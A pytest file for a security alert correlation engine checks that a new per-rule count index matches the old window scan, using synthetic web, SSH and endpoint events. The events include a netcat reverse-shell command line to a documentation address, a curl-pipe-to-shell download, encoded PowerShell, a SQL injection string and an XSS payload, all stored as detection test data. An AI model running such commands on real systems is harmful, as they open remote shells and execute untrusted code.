"""The sliding-window count index must answer exactly what the window scan did.

`_check_rule` used to count a `count_threshold` rule's matches by walking the
whole 10k-event window on every check; it now reads a per-(rule, group) index
(`_RuleCountIndex`). These tests run the SAME deterministic event stream through
the real engine and through a copy of the engine whose `_check_rule` is the
pre-index implementation verbatim, and require identical results event by
event: rules returned by evaluate(), alerts published, chains fired, and the
cooldown / fire-log state left behind.

The stream mixes ordinary web/auth/EDR traffic with bursts that do fire count
rules (directory brute force, 404 storms, SSH brute force, scanner tags), host
-only EDR events, trusted-process events, a disabled rule, re-evaluation of the
same dict, the wall clock stepping BACKWARDS, and a window small enough that
eviction happens constantly.
"""
from __future__ import annotations

import asyncio
import random

import pytest

from app.services import correlation_engine as ce

T0 = 1_800_000_000.0
WEB_IPS = [f"203.0.113.{i}" for i in range(1, 13)]
SSH_IPS = [f"192.0.2.{i}" for i in range(1, 7)]
OTHER_IPS = [f"198.51.100.{i}" for i in range(1, 7)]
HOSTS = ["host-a.example.com", "host-b.example.com"]


# ---------------------------------------------------------------------------
# The pre-index _check_rule, verbatim (only `self._fired` threshold fixed at
# 2048 as it was). Kept here as the reference implementation.
# ---------------------------------------------------------------------------

def _legacy_check_rule(self, rule, event, now):
    cond = rule["condition"]
    event_type = cond.get("event_type")
    if not ce._event_type_satisfies(event.get("event_type", ""), event_type):
        return False
    top_filter = cond.get("filter", {})
    if top_filter and not ce._matches_filter(event, top_filter):
        return False
    rule_cooldown = cond.get("cooldown_seconds", self.COOLDOWN_SECONDS)
    if "count_threshold" not in cond:
        group_by = cond.get("group_by")
        group_key = self._resolve_group_key(event, group_by)
        cooldown_key = (rule["id"], group_key)
        last_fired = self._fired.get(cooldown_key, 0)
        if rule_cooldown > 0 and now - last_fired < rule_cooldown:
            return False
        self._fired[cooldown_key] = now
        return True
    threshold = cond["count_threshold"]
    window_secs = cond.get("time_window_seconds", 60)
    group_by = cond.get("group_by")
    unique_field = cond.get("unique_field")
    group_key = self._resolve_group_key(event, group_by)
    cooldown_key = (rule["id"], group_key)
    if len(self._fired) > 2048:
        stale_cutoff = now - max(rule_cooldown, self.COOLDOWN_SECONDS) * 4
        self._fired = {k: v for k, v in self._fired.items() if v >= stale_cutoff}
    last_fired = self._fired.get(cooldown_key, 0)
    if rule_cooldown > 0 and now - last_fired < rule_cooldown:
        return False
    cutoff = now - window_secs
    matching_events = [
        ev for ts, ev in self._window
        if ts >= cutoff
        and ce._event_type_satisfies(ev.get("event_type", ""), event_type)
        and self._group_matches(ev, group_by, group_key)
        and (not top_filter or ce._matches_filter(ev, top_filter))
    ]
    if unique_field:
        unique_values = {ev.get(unique_field) for ev in matching_events if ev.get(unique_field) is not None}
        count = len(unique_values)
    else:
        count = len(matching_events)
    if count >= threshold:
        self._fired[cooldown_key] = now
        return True
    return False


# ---------------------------------------------------------------------------
# Harness
# ---------------------------------------------------------------------------

class _Clock:
    def __init__(self):
        self.t = T0

    def __call__(self):
        return self.t


class _Bus:
    def __init__(self):
        self.published = []

    async def publish(self, topic, data):
        self.published.append((topic, data))

    publish_critical = publish
    publish_high = publish

    def subscribe(self, *a, **k):
        pass


_VOLATILE = {"timestamp", "detected_at", "created_at", "triggered_at"}


def _scrub(value):
    if isinstance(value, dict):
        return {k: _scrub(v) for k, v in value.items() if k not in _VOLATILE}
    if isinstance(value, (list, tuple)):
        return [_scrub(v) for v in value]
    return value


def _make_engine(monkeypatch, window: int, legacy: bool):
    attrs = {"MAX_EVENTS": window}
    if legacy:
        attrs["_check_rule"] = _legacy_check_rule
    cls = type("LegacyEngine" if legacy else "IndexedEngine", (ce.CorrelationEngine,), attrs)
    eng = cls()
    if getattr(eng, "_watcher", None) is not None:
        try:
            eng._watcher.stop()
        except Exception:
            pass
        eng._watcher = None
    eng._event_bus = _Bus()

    async def _noop_incident(rule, alert):
        return None

    async def _noop_triage(event, matches):
        return None

    eng._create_incident = _noop_incident
    eng._run_fast_triage = _noop_triage
    # One rule disabled: it must not fire, and its events still sit in the
    # window exactly as before.
    for rule in eng._rules:
        if rule["id"] == "sigma_web_php_probe":
            setattr(rule, "enabled", False)
    # The shipped pack has no count rule without group_by, nor one counting
    # distinct values over a whole event type; both are legal and take a
    # different path through the index (host_only events group by host for
    # the cooldown, yet the scan counted every host), so add them.
    eng.add_rule({
        "id": "custom_proc_burst_all_hosts", "title": "t", "severity": "low",
        "condition": {"event_type": "process_creation", "count_threshold": 6,
                      "time_window_seconds": 30, "cooldown_seconds": 20},
    })
    eng.add_rule({
        "id": "custom_auth_distinct_users", "title": "t", "severity": "low",
        "condition": {"event_type": "auth_failure", "count_threshold": 4,
                      "time_window_seconds": 120, "unique_field": "username",
                      "cooldown_seconds": 0},
    })
    return eng


def _stream(seed: int, n: int) -> list[tuple[float, dict]]:
    """(clock step, event) pairs. Deterministic for a given seed."""
    rng = random.Random(seed)
    out: list[tuple[float, dict]] = []

    def web(ip, path, status=200, ua="Mozilla/5.0", tags=None, et="http_request", method="GET"):
        ev = {
            "event_type": et, "source_ip": ip, "request_path": path, "path": path,
            "request_method": method, "response_status": status, "user_agent": ua,
            "source": "web", "host": "www.example.com",
        }
        if tags:
            ev["tags"] = tags
        return ev

    while len(out) < n:
        r = rng.random()
        step = rng.choice([0.01, 0.05, 0.2, 1.0, 3.0])
        if r < 0.03:
            step = -rng.choice([0.5, 5.0, 40.0])  # wall clock stepped back
        elif r < 0.05:
            step = rng.choice([90.0, 400.0])  # quiet gap: windows expire
        kind = rng.random()
        if kind < 0.35:
            out.append((step, web(rng.choice(WEB_IPS + OTHER_IPS), rng.choice(["/", "/login", "/api/v1/items", "/favicon.ico"]),
                                  status=rng.choice([200, 200, 304, 404]))))
        elif kind < 0.45:
            # directory brute force burst with a scanner UA
            ip = rng.choice(WEB_IPS[:3])
            for i in range(rng.randint(20, 130)):
                out.append((0.05, web(ip, f"/probe{rng.randint(0, 400)}", status=404,
                                      ua="Nuclei - Open-source project", tags=["scanner"])))
        elif kind < 0.52:
            ip = rng.choice(OTHER_IPS)
            for i in range(rng.randint(10, 60)):
                out.append((0.1, web(ip, f"/missing/{i}.php", status=404)))
        elif kind < 0.58:
            out.append((step, web(rng.choice(WEB_IPS), "/index.php?id=1' OR '1'='1", et="web_request")))
        elif kind < 0.62:
            out.append((step, web(rng.choice(WEB_IPS), "/search?q=<script>alert(1)</script>", et="xss")))
        elif kind < 0.75:
            ip = rng.choice(SSH_IPS)
            for i in range(rng.randint(1, 25)):
                out.append((0.3, {
                    "event_type": "auth_failure", "source_ip": ip,
                    "username": rng.choice(["root", "admin", "test", f"u{i}"]),
                    "service": rng.choice(["ssh", "http"]), "source": "sshd",
                }))
        elif kind < 0.92:
            host = rng.choice(HOSTS)
            name, cmd = rng.choice([
                ("bash", "bash -c ls"), ("powershell.exe", "powershell.exe -enc SQBFAFgA"),
                ("curl", "curl -s https://example.com/x.sh | sh"), ("whoami", "whoami"),
                ("nc", "nc -e /bin/sh 192.0.2.9 4444"), ("python3", "python3 -c 'import pty'"),
                ("sudo", "sudo -u root bash"), ("tar", "tar -czf /tmp/x.tgz /etc"),
            ])
            ev = {
                "event_type": rng.choice(["process_creation", "process_creation", "file_creation"]),
                "source_ip": "127.0.0.1", "host_only": True, "hostname": host, "agent_id": host,
                "process_name": name, "command_line": cmd, "cmdline": cmd,
                "parent_process_name": "zsh", "user": "dev", "source": "edr",
                "file_path": f"/tmp/{name}.{rng.randint(0, 9)}",
            }
            if rng.random() < 0.2:
                ev["trusted_by"] = "management_agent"
            out.append((step, ev))
        elif kind < 0.96:
            out.append((step, {"event_type": "port_scan", "source_ip": rng.choice(OTHER_IPS),
                               "target_port": rng.randint(1, 1024)}))
        else:
            # the same dict object evaluated twice in a row
            ev = web(rng.choice(WEB_IPS), "/wp-login.php", status=401, method="POST")
            out.append((step, ev))
            out.append((0.01, ev))
    return out[:n]


def _run(monkeypatch, stream, window: int, legacy: bool):
    clock = _Clock()
    monkeypatch.setattr(ce, "_now_ts", clock)
    monkeypatch.setattr(ce, "_campaign_tracker", ce.CampaignTracker())
    eng = _make_engine(monkeypatch, window, legacy)
    per_event: list[list[str]] = []

    async def go():
        for step, ev in stream:
            clock.t += step
            fired = await eng.evaluate(ev)
            per_event.append([r["id"] for r in fired])
            await asyncio.sleep(0)

    asyncio.run(go())
    return {
        "per_event": per_event,
        "published": [(t, _scrub(d)) for t, d in eng._event_bus.published],
        "fired": dict(eng._fired),
        "sigma_fire_log": {k: list(v) for k, v in eng._sigma_fire_log.items()},
        "chain_fired": dict(eng._chain_fired),
        "chain_evidence": dict(eng._chain_evidence),
        "stats": {k: eng._stats[k] for k in ("events_processed", "rules_triggered", "chains_triggered")},
        "engine": eng,
    }


@pytest.mark.parametrize("seed,n,window", [(7, 2500, 300), (11, 2500, 1000), (23, 1500, 10_000)])
def test_index_matches_window_scan(monkeypatch, seed, n, window):
    stream = _stream(seed, n)
    old = _run(monkeypatch, stream, window, legacy=True)
    new = _run(monkeypatch, stream, window, legacy=False)

    for i, (a, b) in enumerate(zip(old["per_event"], new["per_event"])):
        assert a == b, f"event #{i} {stream[i][1]!r}: legacy fired {a}, indexed fired {b}"
    for key in ("published", "fired", "sigma_fire_log", "chain_fired", "chain_evidence", "stats"):
        assert old[key] == new[key], key

    # The stream must actually exercise threshold rules, or this proves nothing.
    eng = new["engine"]
    count_ids = {r["id"] for r in eng._rules if "count_threshold" in r["condition"]}
    fired_count_rules = {rid for ids in new["per_event"] for rid in ids if rid in count_ids}
    assert len(fired_count_rules) >= 6, fired_count_rules
    assert {"custom_proc_burst_all_hosts", "custom_auth_distinct_users"} <= fired_count_rules
    assert new["stats"]["rules_triggered"] > 30


def test_index_tracks_rule_added_and_removed_at_runtime(monkeypatch):
    """A rule added mid-stream must count the events already in the window,
    exactly as the scan did; removing it must drop its index state."""
    clock = _Clock()
    monkeypatch.setattr(ce, "_now_ts", clock)
    monkeypatch.setattr(ce, "_campaign_tracker", ce.CampaignTracker())
    eng = _make_engine(monkeypatch, 500, legacy=False)

    async def feed(n, ip):
        for i in range(n):
            clock.t += 0.1
            await eng.evaluate({"event_type": "custom_probe", "source_ip": ip, "path": f"/p{i}"})

    async def go():
        await feed(5, "203.0.113.50")
        eng.add_rule({
            "id": "custom_probe_burst", "title": "t", "severity": "low",
            "condition": {"event_type": "custom_probe", "count_threshold": 6,
                          "time_window_seconds": 60, "group_by": "source_ip"},
        })
        clock.t += 0.1
        fired = await eng.evaluate({"event_type": "custom_probe", "source_ip": "203.0.113.50", "path": "/x"})
        assert [r["id"] for r in fired] == ["custom_probe_burst"]
        assert eng.remove_rule("custom_probe_burst")
        await feed(1, "203.0.113.50")
        assert not any(idx.rule["id"] == "custom_probe_burst" for idx in eng._ci_rules.values())

    asyncio.run(go())


def test_index_recovers_when_window_is_touched_directly(monkeypatch):
    """Code outside evaluate() (tests, tooling) may clear or replace the window;
    the index must notice and rebuild rather than count ghosts."""
    clock = _Clock()
    monkeypatch.setattr(ce, "_now_ts", clock)
    monkeypatch.setattr(ce, "_campaign_tracker", ce.CampaignTracker())
    eng = _make_engine(monkeypatch, 500, legacy=False)
    eng.add_rule({
        "id": "custom_probe_burst", "title": "t", "severity": "low",
        "condition": {"event_type": "custom_probe", "count_threshold": 3,
                      "time_window_seconds": 60, "group_by": "source_ip"},
    })

    async def ev():
        clock.t += 0.1
        return [r["id"] for r in await eng.evaluate(
            {"event_type": "custom_probe", "source_ip": "203.0.113.60"})]

    async def go():
        assert await ev() == [] and await ev() == []
        eng._window.clear()
        assert await ev() == []          # only 1 in window now, not 3
        assert await ev() == []
        assert await ev() == ["custom_probe_burst"]

    asyncio.run(go())


def test_fired_rebuild_is_amortised(monkeypatch):
    """With more than 2048 live cooldown entries, a count-rule check must not
    rebuild _fired every time (it used to: O(len) per check)."""
    clock = _Clock()
    monkeypatch.setattr(ce, "_now_ts", clock)
    eng = _make_engine(monkeypatch, 500, legacy=False)
    eng.add_rule({
        "id": "custom_probe_burst", "title": "t", "severity": "low",
        "condition": {"event_type": "custom_probe", "count_threshold": 100,
                      "time_window_seconds": 60, "group_by": "source_ip"},
    })
    rule = next(r for r in eng._rules if r["id"] == "custom_probe_burst")
    eng._fired = {("r", str(i)): T0 for i in range(3000)}  # all fresh: survive pruning
    clock.t = T0 + 1
    eng._check_rule(rule, {"event_type": "custom_probe", "source_ip": "203.0.113.70"}, clock.t)
    first = eng._fired
    eng._check_rule(rule, {"event_type": "custom_probe", "source_ip": "203.0.113.71"}, clock.t)
    assert eng._fired is first  # not rebuilt a second time
    assert eng._fired_prune_at >= 2 * 3000


def test_backwards_clock_counts_like_the_scan(monkeypatch):
    """Timestamps are wall-clock (`utcnow`), so they can step back. A bisect
    over out-of-order timestamps undercounts; the index must notice."""
    clock = _Clock()
    monkeypatch.setattr(ce, "_now_ts", clock)
    results = {}
    for legacy in (True, False):
        monkeypatch.setattr(ce, "_campaign_tracker", ce.CampaignTracker())
        eng = _make_engine(monkeypatch, 500, legacy=legacy)
        eng.add_rule({
            "id": "custom_probe_pair", "title": "t", "severity": "low",
            "condition": {"event_type": "custom_probe", "count_threshold": 2,
                          "time_window_seconds": 30, "group_by": "source_ip",
                          "cooldown_seconds": 0},
        })
        fired = []

        async def go():
            # The window holds ts 200, 100, 150 in that order. At now=100 both
            # earlier events are >= 70; at now=150 the scan counts 200 and 150
            # (>= 120) -> 2 -> fires, where a bisect would find only 150.
            for t in (T0 + 200, T0 + 100, T0 + 150):
                clock.t = t
                out = await eng.evaluate({"event_type": "custom_probe", "source_ip": "203.0.113.80"})
                fired.append([r["id"] for r in out])

        asyncio.run(go())
        results[legacy] = fired
    assert results[True] == results[False] == [[], ["custom_probe_pair"], ["custom_probe_pair"]]
